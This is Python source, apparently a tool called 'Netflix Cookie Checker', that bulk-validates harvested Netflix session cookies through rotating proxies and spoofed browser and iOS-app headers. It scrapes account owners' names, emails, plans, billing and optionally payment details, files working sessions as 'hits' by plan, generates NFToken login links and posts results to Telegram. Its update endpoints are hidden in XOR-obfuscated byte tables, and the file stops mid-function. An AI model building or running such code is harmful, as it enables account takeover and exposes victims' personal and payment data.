import copy
import html
import json
import os
import queue
import random
import re
import shutil
import string
import sys
import threading
import time
import unicodedata
import urllib.parse
import zipfile
from datetime import datetime, timedelta, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import quote

import requests
from requests.adapters import HTTPAdapter
from urllib3.exceptions import InsecureRequestWarning
from urllib3.util.retry import Retry

# ----------------------------------------------------------------------
# Environment & Default Configuration (env overrides config.json)
# ----------------------------------------------------------------------
def _env_int(name, default):
    raw = os.environ.get(name, "").strip()
    if not raw:
        return default
    try:
        return int(raw)
    except ValueError:
        return default

def _env_bool(name, default):
    raw = os.environ.get(name, "").strip().lower()
    if not raw:
        return default
    return raw in {"1", "true", "yes", "on"}

VPS_ROOT = os.environ.get("VPS_ROOT", "/data/vps_checker").strip() or "/data/vps_checker"
HITS_WATCH_DIR = os.environ.get("HITS_WATCH_DIR", os.path.join(VPS_ROOT, "hits"))
RESULTS_ROOT = os.environ.get("RESULTS_ROOT", os.path.join(VPS_ROOT, "Results"))
EXTRACTED_ROOT = os.environ.get("EXTRACTED_ROOT", os.path.join(VPS_ROOT, "extracted"))
DEFAULT_THREADS = max(1, _env_int("DEFAULT_THREADS", 40))
MAX_THREADS = max(DEFAULT_THREADS, _env_int("MAX_THREADS", 300))
NFTOKEN_REFRESH_MARGIN_SECONDS = max(30, _env_int("NFTOKEN_REFRESH_MARGIN_SECONDS", 300))

HIT_PLAN_FOLDERS = (
    "Mobile",
    "Basic",
    "Standard",
    "Standard with ads",
    "Premium",
)

# Standard Telegram message_effect_id presets (private chats; falls back cleanly if rejected)
MESSAGE_EFFECT_PRESETS = {
    "fire": ("🔥 Fire", "5104841245755180586"),
    "party": ("🎉 Party", "5046509860389126442"),
    "heart": ("❤️ Heart", "5159385139981059251"),
    "like": ("👍 Like", "5107584321108051014"),
    "none": ("🚫 Off", ""),
}

SPINNER_FRAMES = ("⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏")

SOURCE_ENDPOINTS = (
    "https://www.netflix.com/account/membership",
    "https://www.netflix.com/YourAccount",
)

SOURCE_USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
)

DEFAULT_CONFIG = {
    "txt_fields": {
        "name": True,
        "email": True,
        "max_streams": True,
        "plan_price": True,
        "plan": True,
        "country": True,
        "member_since": True,
        "next_billing": True,
        "extra_members": True,
        "payment_method": True,
        "card": False,
        "phone": False,
        "quality": True,
        "hold_status": True,
        "email_verified": False,
        "membership_status": True,
        "profiles": True,
        "user_guid": False,
    },
    "nftoken": "both",
    "add_emojis": "webhook",
    "notifications": {
        "telegram": {
            "enabled": True,
            "bot_token": "",
            "chat_id": "",
            "mode": "full",
            "plans": "premium",
        }
    },
    "display": {"mode": "simple"},
    "retries": {"error_proxy_attempts": 3, "nftoken_attempts": 1},
    "performance": {
        "request_timeout_seconds": 15,
        "fallback_account_page": False,
        "retry_incomplete_info": False,
        "nftoken_for_free": False,
    },
}

DEFAULT_JSON_CONFIG = json.dumps(DEFAULT_CONFIG, indent=4, ensure_ascii=False)

def _apply_env_overrides(cfg):
    tg = cfg.setdefault("notifications", {}).setdefault("telegram", {})
    for env_key, cfg_key in (
        ("TELEGRAM_BOT_TOKEN", "bot_token"),
        ("TELEGRAM_CHAT_ID", "chat_id"),
        ("TELEGRAM_PLANS", "plans"),
        ("TELEGRAM_MODE", "mode"),
    ):
        val = os.environ.get(env_key, "").strip()
        if val:
            tg[cfg_key] = val
    if os.environ.get("TELEGRAM_ENABLED", "").strip():
        tg["enabled"] = _env_bool("TELEGRAM_ENABLED", True)
    return cfg

def load_config():
    config_path = os.environ.get("CONFIG_PATH", "config.json")
    if os.path.exists(config_path):
        try:
            with open(config_path, "r", encoding="utf-8") as f:
                user_config = json.load(f)
            merged = merge_config(DEFAULT_CONFIG, user_config)
        except Exception as e:
            print(f"Warning: Failed to load {config_path} ({e}). Creating new default.")
            with open(config_path, "w", encoding="utf-8") as f:
                f.write(DEFAULT_JSON_CONFIG)
            merged = copy.deepcopy(DEFAULT_CONFIG)
    else:
        with open(config_path, "w", encoding="utf-8") as f:
            f.write(DEFAULT_JSON_CONFIG)
        merged = copy.deepcopy(DEFAULT_CONFIG)
    return _apply_env_overrides(merged), config_path

def merge_config(default_cfg, user_cfg):
    merged = copy.deepcopy(default_cfg)
    if not isinstance(user_cfg, dict):
        return merged
    for key, value in user_cfg.items():
        if key in merged and isinstance(merged[key], dict) and isinstance(value, dict):
            merged[key] = merge_config(merged[key], value)
        else:
            merged[key] = value
    return merged

def print_config_summary(config, config_source):
    txt_fields = config.get("txt_fields", {})
    nftoken_mode = get_nftoken_mode(config)
    add_emojis_mode = get_add_emojis_mode(config)
    telegram_cfg = config.get("notifications", {}).get("telegram", {})
    display_cfg = config.get("display", {})
    retries_cfg = config.get("retries", {})
    performance_cfg = config.get("performance", {})
    retry_attempts = max(1, retries_cfg.get("error_proxy_attempts", 3))
    request_timeout = max(5, performance_cfg.get("request_timeout_seconds", 15))
    fallback = bool(performance_cfg.get("fallback_account_page", False))
    retry_incomplete = bool(performance_cfg.get("retry_incomplete_info", False))
    nftoken_free = bool(performance_cfg.get("nftoken_for_free", False))
    enabled_txt = [k for k, v in txt_fields.items() if v]
    print("Active Config")
    print(f"- Config file: {config_source}")
    print(f"- VPS root: {VPS_ROOT}")
    print(f"- Results root: {RESULTS_ROOT}")
    print(f"- TXT fields enabled: {', '.join(enabled_txt) if enabled_txt else 'none'}")
    print(f"- NFToken links: {nftoken_mode}")
    print(f"- Emojis: {add_emojis_mode}")
    print(f"- Telegram: {'ON' if telegram_cfg.get('enabled') else 'OFF'} (mode: {telegram_cfg.get('mode', 'full')})")
    print(f"- Display: mode={display_cfg.get('mode', 'log')}")
    print(f"- Retry attempts on proxy/network error: {retry_attempts}")
    print(f"- Request timeout (sec): {request_timeout}")
    print(f"- Account fallback page: {'ON' if fallback else 'OFF'}")
    print(f"- Retry incomplete account pages: {'ON' if retry_incomplete else 'OFF'}")
    print(f"- Generate NFToken for free accounts: {'ON' if nftoken_free else 'OFF'}")
    print("")

# ----------------------------------------------------------------------
# Original hidden text decoding (unchanged)
# ----------------------------------------------------------------------
def _decode_hidden_text(values):
    return "".join(chr(value ^ _pull_bias()) for value in values)

def _stitch_hidden(slot):
    merged = []
    for provider in (_noise_floor, _window_cache, _frame_index):
        for block in provider(slot):
            merged.extend(block)
    return _decode_hidden_text(merged)

def _pull_bias():
    anchor = (11, 7, 5)
    return sum(anchor)

_NOISE_FLOOR_MAP = {
    53: ((127, 99, 99, 103, 100, 45, 56, 56, 112, 126),),
    73: ((127, 99, 122),),
    29: (
        (127, 99, 99, 103, 100, 45, 56, 56, 112, 126, 99, 127, 98, 117, 57, 116, 120, 122),
        (56, 127, 118, 101, 100, 127, 126, 99, 124, 118, 122, 117, 120, 125),
    ),
    59: ((127, 99, 99, 103, 100, 45, 56, 56, 118, 103, 126, 57),),
    79: ((66, 103, 115, 118, 99, 114),),
    89: ((83, 120, 96, 121, 123, 120, 118, 115),),
    47: ((127, 99, 99, 103, 100, 45, 56, 56, 115, 126),),
    97: ((83, 120, 96, 121, 123, 120, 118, 115),),
}
def _noise_floor(slot):
    return _NOISE_FLOOR_MAP.get(slot, ())

_WINDOW_CACHE_MAP = {
    53: ((99, 127, 98, 117, 57, 116, 120, 122, 56),),
    73: ((123, 72, 98),),
    29: ((56, 89, 114, 99, 113, 123, 126, 111, 58, 84, 120, 120, 124, 126, 114),),
    59: ((112, 126, 99, 127, 98, 117, 57, 116, 120, 122, 56, 101, 114, 103),),
    79: ((55, 118, 97, 118, 126, 123, 118, 117),),
    83: ((55, 58),),
    89: ((55, 113, 101, 120, 122, 55, 80, 126),),
    47: ((100, 116, 120, 101, 115, 57, 112, 112, 56, 83),),
    97: ((55, 113, 101, 120, 122, 55, 83, 126),),
}
def _window_cache(slot):
    return _WINDOW_CACHE_MAP.get(slot, ())

_FRAME_INDEX_MAP = {
    59: ((120, 100, 56),),
    61: ((56, 101, 114, 123, 114, 118, 100, 114, 100, 56, 123, 118, 99, 114, 100, 99),),
    67: ((118, 103, 103, 123, 126, 116, 118, 99, 126, 120, 121, 56, 97, 121, 115, 57, 112, 126, 99, 127, 98, 117, 60, 125, 100, 120, 121),),
    71: ((89, 114, 99, 113, 123, 126, 111, 84, 127, 114, 116, 124, 114, 101, 56),),
    73: ((101, 123),),
    79: ((123, 114, 45, 55, 97),),
    83: ((41, 55),),
    89: ((99, 95, 98, 117, 55, 45, 55),),
    29: ((58, 84, 127, 114, 116, 124, 114, 101),),
    47: ((78, 93, 81, 82, 46, 121, 98, 34, 79),),
    97: ((100, 116, 120, 101, 115, 45, 55),),
}
def _frame_index(slot):
    return _FRAME_INDEX_MAP.get(slot, ())

# ----------------------------------------------------------------------
# Version check and update
# ----------------------------------------------------------------------
def parse_version_parts(value):
    cleaned = str(value or "").strip().lower().lstrip("v")
    parts = []
    for part in cleaned.split("."):
        match = re.match(r"(\d+)", part)
        parts.append(int(match.group(1)) if match else 0)
    while len(parts) < 3:
        parts.append(0)
    return tuple(parts)

def is_newer_version(current_version, latest_version):
    current_parts = parse_version_parts(current_version)
    latest_parts = parse_version_parts(latest_version)
    max_len = max(len(current_parts), len(latest_parts))
    current_parts += (0,) * (max_len - len(current_parts))
    latest_parts += (0,) * (max_len - len(latest_parts))
    return latest_parts > current_parts

def _resolve_update_endpoints():
    repo_url = _stitch_hidden(29)
    repo_root = _stitch_hidden(53)
    api_prefix = _stitch_hidden(59)
    api_suffix = _stitch_hidden(61)
    accept_value = _stitch_hidden(67)
    agent_prefix = _stitch_hidden(71)
    repo_path = repo_url.replace(repo_root, "", 1).strip("/")
    return {
        "repo_url": repo_url,
        "api_url": f"{api_prefix}{repo_path}{api_suffix}",
        "discord_url": _stitch_hidden(47),
        "accept_value": accept_value,
        "agent_value": f"{agent_prefix}{APP_VERSION}",
    }

def _render_update_notice(latest_version, github_url, discord_url):
    Bulizcodex = "=" * 98
    print(Bulizcodex)
    print("Netflix Cookie Checker")
    print(f"Version: {APP_VERSION}")
    print(Bulizcodex)
    print("Owner : @Bouliizz")
    print("Main Channel: https://t.me/Boulizcloudd")
    print(Bulizcodex)
    print()

def check_for_updates():
    update_meta = _resolve_update_endpoints()
    try:
        response = requests.get(
            update_meta["api_url"],
            headers={
                "Accept": update_meta["accept_value"],
                "User-Agent": update_meta["agent_value"],
            },
            timeout=5,
        )
        if response.status_code != 200:
            return
        payload = response.json()
        if not isinstance(payload, dict):
            return
        latest_version = str(payload.get("tag_name") or payload.get("name") or "").strip()
        if not latest_version or not is_newer_version(APP_VERSION, latest_version):
            return
        github_url = payload.get(_stitch_hidden(73)) or update_meta["repo_url"]
        _render_update_notice(latest_version, github_url, update_meta["discord_url"])
    except Exception:
        return

# ----------------------------------------------------------------------
# Constants and helpers
# ----------------------------------------------------------------------
BANNER = r"""
Netflix Cookie Checker
"""
APP_VERSION = "4.7.0"

cookies_folder = os.path.join(VPS_ROOT, "cookies")
failed_folder = os.path.join(VPS_ROOT, "failed")
broken_folder = os.path.join(VPS_ROOT, "broken")
proxy_file = os.path.join(VPS_ROOT, "proxy.txt")

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

def create_base_folders():
    for folder in [VPS_ROOT, HITS_WATCH_DIR, RESULTS_ROOT, EXTRACTED_ROOT, cookies_folder, failed_folder, broken_folder]:
        os.makedirs(folder, exist_ok=True)
    for plan_name in HIT_PLAN_FOLDERS:
        os.makedirs(os.path.join(RESULTS_ROOT, "hits", plan_name), exist_ok=True)
    if not os.path.exists(proxy_file) and os.path.exists("proxy.txt"):
        shutil.copy2("proxy.txt", proxy_file)
    if not os.path.exists(proxy_file):
        with open(proxy_file, "w", encoding="utf-8") as f:
            f.write("# ip:port\n")

def cleanup_stale_temp_files():
    for root in (failed_folder, broken_folder, EXTRACTED_ROOT):
        if not os.path.exists(root):
            continue
        for current_root, _, files in os.walk(root):
            for filename in files:
                if filename.lower().endswith(".tmp"):
                    try:
                        os.remove(os.path.join(current_root, filename))
                    except Exception:
                        pass

def is_plan_allowed_for_notifications(channel_cfg, plan_key):
    plans_value = (channel_cfg or {}).get("plans", "all")
    if plans_value is None:
        return True
    if isinstance(plans_value, str):
        normalized = plans_value.strip().lower()
        if normalized in {"", "all", "*"}:
            return True
        allowed = {item.strip().lower() for item in normalized.split(",") if item.strip()}
        return (plan_key or "").lower() in allowed
    if isinstance(plans_value, (list, tuple, set)):
        allowed = {str(item).strip().lower() for item in plans_value if str(item).strip()}
        return True if not allowed else (plan_key or "").lower() in allowed
    return True

def get_canonical_output_label(plan_key):
    canonical_labels = {
        "premium": "Premium",
        "standard_with_ads": "Standard with ads",
        "standard": "Standard",
        "basic": "Basic",
        "mobile": "Mobile",
        "extra_member_premium": "Premium",
        "free": "Free",
        "duplicate": "Duplicate",
        "unknown": "Unknown",
    }
    return canonical_labels.get(plan_key, "Unknown")

def write_text_file_safely(path, content):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    text_content = content if isinstance(content, str) else str(content or "")
    data = text_content.encode("utf-8", errors="replace")
    with open(path, "wb") as out_f:
        out_f.write(data)
        out_f.flush()
        try:
            os.fsync(out_f.fileno())
        except OSError:
            pass

def load_proxies():
    proxies = []
    if os.path.exists(proxy_file):
        with open(proxy_file, "r", encoding="utf-8") as f:
            for line in f:
                proxy = _parse_proxy_line(line)
                if proxy:
                    proxies.append(proxy)
    return proxies

def _parse_proxy_line(line):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    line = re.sub(r"^([a-zA-Z][a-zA-Z0-9+.-]*):/+", r"\1://", line)
    url_like = re.match(
        r"^(?P<scheme>https?|socks5h?|socks4a?)://"
        r"(?:(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@)?"
        r"(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$",
        line,
        flags=re.IGNORECASE,
    )
    if url_like:
        d = url_like.groupdict()
        return _build_proxy_dict(d["scheme"].lower(), d["host"], d["port"], d.get("user"), d.get("password"))
    m = re.match(r"^(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$", line)
    if m:
        d = m.groupdict()
        return _build_proxy_dict("http", d["host"], d["port"])
    return None

def _build_proxy_dict(scheme, host, port, user=None, password=None):
    host = host.strip().strip("[]")
    proxy_url = f"{scheme}://{user}:{password}@{host}:{port}" if (user is not None and password is not None) else f"{scheme}://{host}:{port}"
    return {"http": proxy_url, "https": proxy_url}

# ----------------------------------------------------------------------
# Cookie extraction
# ----------------------------------------------------------------------
LOGIN_REQUIRED_NETFLIX_COOKIES = ("NetflixId",)
OPTIONAL_NETFLIX_COOKIES = ("SecureNetflixId", "nfvdid", "OptanonConsent")
ALL_NETFLIX_COOKIE_NAMES = set(LOGIN_REQUIRED_NETFLIX_COOKIES + OPTIONAL_NETFLIX_COOKIES)
CANONICAL_NETFLIX_COOKIE_NAMES = {name.lower(): name for name in ALL_NETFLIX_COOKIE_NAMES}

def is_netflix_domain(domain):
    normalized = str(domain or "").strip().replace("#HttpOnly_", "", 1)
    return "netflix." in normalized.lower()

def canonicalize_netflix_cookie_name(name):
    normalized = str(name or "").strip()
    return CANONICAL_NETFLIX_COOKIE_NAMES.get(normalized.lower(), normalized)

def has_required_netflix_cookies(cookie_dict):
    if not isinstance(cookie_dict, dict):
        return False
    return all(decode_netflix_value(cookie_dict.get(k)) for k in LOGIN_REQUIRED_NETFLIX_COOKIES)

def is_netflix_cookie_entry(domain, name):
    return canonicalize_netflix_cookie_name(name) in ALL_NETFLIX_COOKIE_NAMES or is_netflix_domain(domain)

def split_netscape_cookie_columns(line):
    stripped = line.strip()
    if not stripped or (stripped.startswith("#") and not stripped.startswith("#HttpOnly_")):
        return []
    if stripped.startswith("#HttpOnly_"):
        stripped = stripped[len("#HttpOnly_"):]
    parts = stripped.split("\t")
    if len(parts) >= 7:
        return parts[:6] + ["\t".join(parts[6:])]
    parts = re.split(r"\s+", stripped, maxsplit=6)
    return parts if len(parts) >= 7 else []

def is_netscape_cookie_line(line):
    parts = split_netscape_cookie_columns(line)
    if len(parts) < 7:
        return False
    return (
        parts[1].upper() in ("TRUE", "FALSE")
        and parts[3].upper() in ("TRUE", "FALSE")
        and bool(re.match(r"^-?\d+(?:\.\d+)?$", parts[4].strip()))
    )

def build_netscape_cookie_entry(domain, tail_match, path, secure, expires, name, value, position):
    return {
        "domain": str(domain or "").replace("#HttpOnly_", "", 1),
        "tail_match": "TRUE" if str(tail_match).upper() == "TRUE" else "FALSE",
        "path": str(path or "/"),
        "secure": "TRUE" if str(secure).upper() == "TRUE" else "FALSE",
        "expires": str(expires or "0").strip(),
        "name": canonicalize_netflix_cookie_name(name),
        "value": str(value or ""),
        "position": position,
    }

def format_netscape_cookie_entry(entry):
    return f"{entry['domain']}\t{entry['tail_match']}\t{entry['path']}\t{entry['secure']}\t{entry['expires']}\t{entry['name']}\t{entry['value']}"

def extract_netscape_cookie_entries(raw_text):
    entries = []
    for index, line in enumerate(raw_text.splitlines()):
        if not is_netscape_cookie_line(line):
            continue
        parts = split_netscape_cookie_columns(line)
        name = canonicalize_netflix_cookie_name(parts[5])
        if is_netflix_cookie_entry(parts[0], name):
            entries.append(build_netscape_cookie_entry(parts[0], parts[1], parts[2], parts[3], parts[4], name, parts[6], index))
    return entries

def extract_json_cookie_entries(content):
    try:
        json_data = json.loads(content)
    except Exception:
        return []
    if isinstance(json_data, dict):
        json_data = json_data.get("cookies") if isinstance(json_data.get("cookies"), list) else [json_data]
    if not isinstance(json_data, list):
        return []
    entries = []
    for index, cookie in enumerate(json_data):
        if not isinstance(cookie, dict):
            continue
        domain = cookie.get("domain", "")
        name = canonicalize_netflix_cookie_name(cookie.get("name", ""))
        if is_netflix_cookie_entry(domain, name):
            entries.append(build_netscape_cookie_entry(
                domain, "TRUE" if str(domain).startswith(".") else "FALSE",
                cookie.get("path", "/"), "TRUE" if cookie.get("secure", False) else "FALSE",
                cookie.get("expirationDate", 0), name, cookie.get("value", ""), index,
            ))
    return entries

def extract_raw_cookie_entries(raw_text):
    pattern = re.compile(
        rf"(?:['\"])?(?P<name>{'|'.join(sorted((re.escape(name) for name in ALL_NETFLIX_COOKIE_NAMES), key=len, reverse=True))})(?:['\"])?"
        r"\s*(?:=|:)\s*(?P<value>\"[^\"]*\"|'[^']*'|[^;\s]+)",
        re.IGNORECASE,
    )
    entries = []
    for index, match in enumerate(pattern.finditer(raw_text)):
        name = canonicalize_netflix_cookie_name(match.group("name"))
        val = match.group("value").strip("\"'").rstrip(",")
        entries.append(build_netscape_cookie_entry(".netflix.com", "TRUE", "/", "TRUE" if name == "SecureNetflixId" else "FALSE", "0", name, val, index))
    return entries

def cookies_dict_from_netscape(netscape_text):
    cookies = {}
    for line in netscape_text.splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) >= 7 and is_netflix_cookie_entry(parts[0], parts[5]):
            cookies[canonicalize_netflix_cookie_name(parts[5])] = parts[6]
    return cookies

def build_cookie_bundles_from_entries(entries):
    if not entries:
        return []
    by_name = {}
    for entry in entries:
        if entry.get("name"):
            by_name.setdefault(entry["name"], []).append(entry)
    if not by_name:
        return []
    count = len(by_name.get("NetflixId", [])) or max(len(v) for v in by_name.values())
    bundles = []
    for idx in range(count):
        selected = []
        for name_entries in by_name.values():
            if idx < len(name_entries):
                selected.append(name_entries[idx])
            elif len(name_entries) == 1:
                selected.append(name_entries[0])
        selected = sorted(selected, key=lambda item: item.get("position", 0))
        netscape_text = "\n".join(format_netscape_cookie_entry(e) for e in selected)
        bundles.append({"index": idx + 1, "total": count, "netscape_text": netscape_text, "cookies": cookies_dict_from_netscape(netscape_text)})
    return bundles

def extract_netflix_cookie_bundles(content):
    for extractor in (extract_json_cookie_entries, extract_netscape_cookie_entries, extract_raw_cookie_entries):
        bundles = build_cookie_bundles_from_entries(extractor(content))
        if bundles:
            return bundles
    return []

# ----------------------------------------------------------------------
# Enhanced Source Membership Extraction (reactContext + graphql + regex)
# ----------------------------------------------------------------------
def decode_netflix_value(value):
    if value is None:
        return None
    cleaned = html.unescape(str(value))
    for source, target in {"\\x20": " ", "\\u00A0": " ", "\\u00a0": " ", "&nbsp;": " "}.items():
        cleaned = cleaned.replace(source, target)
    cleaned = cleaned.replace("\\/", "/").replace('\\"', '"').replace("\\n", " ").replace("\\t", " ")
    for _ in range(3):
        prev = cleaned
        cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), cleaned)
        cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)), cleaned)
        cleaned = cleaned.replace("\\\\", "\\")
        if cleaned == prev:
            break
    cleaned = re.sub(r"\s+", " ", cleaned).strip()
    return cleaned or None

def _locate_node(payload, path):
    node = payload
    for step in path:
        if isinstance(node, dict) and step in node:
            node = node[step]
        elif isinstance(node, list) and isinstance(step, int) and 0 <= step < len(node):
            node = node[step]
        else:
            return None
    return node

def _dig_value(payload, keys):
    if isinstance(payload, dict):
        for k, v in payload.items():
            if k in keys:
                if isinstance(v, bool):
                    return v
                if isinstance(v, (int, float)):
                    return str(v)
                if isinstance(v, str) and v.strip():
                    return decode_netflix_value(v.strip())
                if isinstance(v, dict) and "value" in v:
                    inner = v["value"]
                    if isinstance(inner, bool):
                        return inner
                    if isinstance(inner, (int, float)):
                        return str(inner)
                    if isinstance(inner, str) and inner.strip():
                        return decode_netflix_value(inner.strip())
            found = _dig_value(v, keys)
            if found is not None:
                return found
    elif isinstance(payload, list):
        for item in payload:
            found = _dig_value(item, keys)
            if found is not None:
                return found
    return None

def _extract_react_context(markup):
    offset = markup.find("reactContext")
    if offset == -1:
        return None
    start = markup.find("{", offset)
    if start == -1:
        return None
    depth, end = 0, -1
    for i in range(start, len(markup)):
        ch = markup[i]
        if ch == "{":
            depth += 1
        elif ch == "}":
            depth -= 1
            if depth == 0:
                end = i
                break
    if end == -1:
        return None
    snippet = re.sub(r"\\x([0-9a-fA-F]{2})", r"\\u00\1", html.unescape(markup[start : end + 1]))
    try:
        return json.loads(snippet)
    except Exception:
        return None

def parse_boolean_value(value):
    if isinstance(value, bool):
        return value
    cleaned = decode_netflix_value(value)
    if cleaned is None:
        return None
    lowered = cleaned.strip().lower()
    if lowered in {"true", "yes", "1", "on"}:
        return True
    if lowered in {"false", "no", "0", "off"}:
        return False
    return None

def format_boolean_label(value):
    parsed = parse_boolean_value(value)
    return "Yes" if parsed is True else ("No" if parsed is False else None)

def merge_info(primary, fallback):
    merged = dict(fallback or {})
    for k, v in (primary or {}).items():
        if v not in (None, "", [], {}):
            merged[k] = v
    return merged

def has_complete_account_info(info):
    if not info:
        return False
    return all(info.get(f) and info.get(f) != "null" for f in ("countryOfSignup", "membershipStatus", "localizedPlanName", "videoQuality"))

def extract_info_from_graphql_payload(response_text):
    try:
        payload = json.loads(response_text)
    except Exception:
        return {}
    data = payload.get("data") if isinstance(payload, dict) else None
    if not isinstance(data, dict):
        return {}
    ga = data.get("growthAccount") or {}
    cp = data.get("currentProfile") or {}
    cur_plan = ((ga.get("currentPlan") or {}).get("plan") or {})
    nxt_plan = ((ga.get("nextPlan") or {}).get("plan") or {})
    nxt_bill = ga.get("nextBillingDate") or {}
    info = {
        "accountOwnerName": decode_netflix_value(cp.get("name")),
        "email": decode_netflix_value((((cp.get("growthEmail") or {}).get("email") or {}).get("value"))),
        "countryOfSignup": decode_netflix_value(((ga.get("countryOfSignUp") or {}).get("code"))),
        "memberSince": decode_netflix_value(ga.get("memberSince")),
        "nextBillingDate": decode_netflix_value(nxt_bill.get("localDate") or nxt_bill.get("date")),
        "membershipStatus": decode_netflix_value(ga.get("membershipStatus")),
        "localizedPlanName": decode_netflix_value(cur_plan.get("name") or nxt_plan.get("name")),
        "videoQuality": decode_netflix_value(cur_plan.get("videoQuality")),
    }
    return {k: v for k, v in info.items() if v not in (None, "", [], {})}

def extract_info_from_source_markup(markup):
    info = {}
    rc = _extract_react_context(markup)
    if isinstance(rc, dict):
        user = _locate_node(rc, ("models", "userInfo", "data")) or {}
        info["accountOwnerName"] = _dig_value(user, ["accountOwnerName", "firstName", "displayName"]) or _dig_value(rc, ["accountOwnerName"])
        info["email"] = _dig_value(user, ["emailAddress", "profileEmailAddress", "email"]) or _dig_value(rc, ["emailAddress"])
        info["countryOfSignup"] = _dig_value(user, ["countryOfSignup", "signupCountry", "currentCountry"]) or _dig_value(rc, ["countryOfSignup"])
        info["membershipStatus"] = _dig_value(user, ["membershipStatus", "status"]) or _dig_value(rc, ["membershipStatus"])
        info["localizedPlanName"] = _dig_value(rc, ["localizedPlanName", "planName", "currentPlan"])
        info["videoQuality"] = _dig_value(rc, ["maxVideoQuality", "videoQuality"])
        info["nextBillingDate"] = _dig_value(rc, ["formattedNextBillingDate", "nextBillingDate"])
        info["holdStatus"] = format_boolean_label(_dig_value(rc, ["isOnHold", "holdStatus"]))
    for m in re.finditer(r'<script id="netflix-graphql" type="application/json">(.*?)</script>', markup, re.DOTALL):
        info = merge_info(info, extract_info_from_graphql_payload(m.group(1)))
    return {k: v for k, v in info.items() if v not in (None, "", [], {})}

def extract_info(response_text):
    graphql_info = extract_info_from_graphql_payload(response_text)
    source_info = extract_info_from_source_markup(response_text)
    extracted = merge_info(source_info, graphql_info)
    for k, pat in (
        ("accountOwnerName", r'"(?:accountOwnerName|firstName)"\s*:\s*"([^"]+)"'),
        ("email", r'"(?:emailAddress|email)"\s*:\s*"([^"]+)"'),
        ("countryOfSignup", r'"(?:currentCountry|countryOfSignup)"\s*:\s*"([^"]+)"'),
        ("membershipStatus", r'"membershipStatus"\s*:\s*"([^"]+)"'),
        ("localizedPlanName", r'"(?:localizedPlanName|planName)"\s*:\s*"([^"]+)"'),
        ("videoQuality", r'"(?:videoQuality|quality)"\s*:\s*"([^"]+)"'),
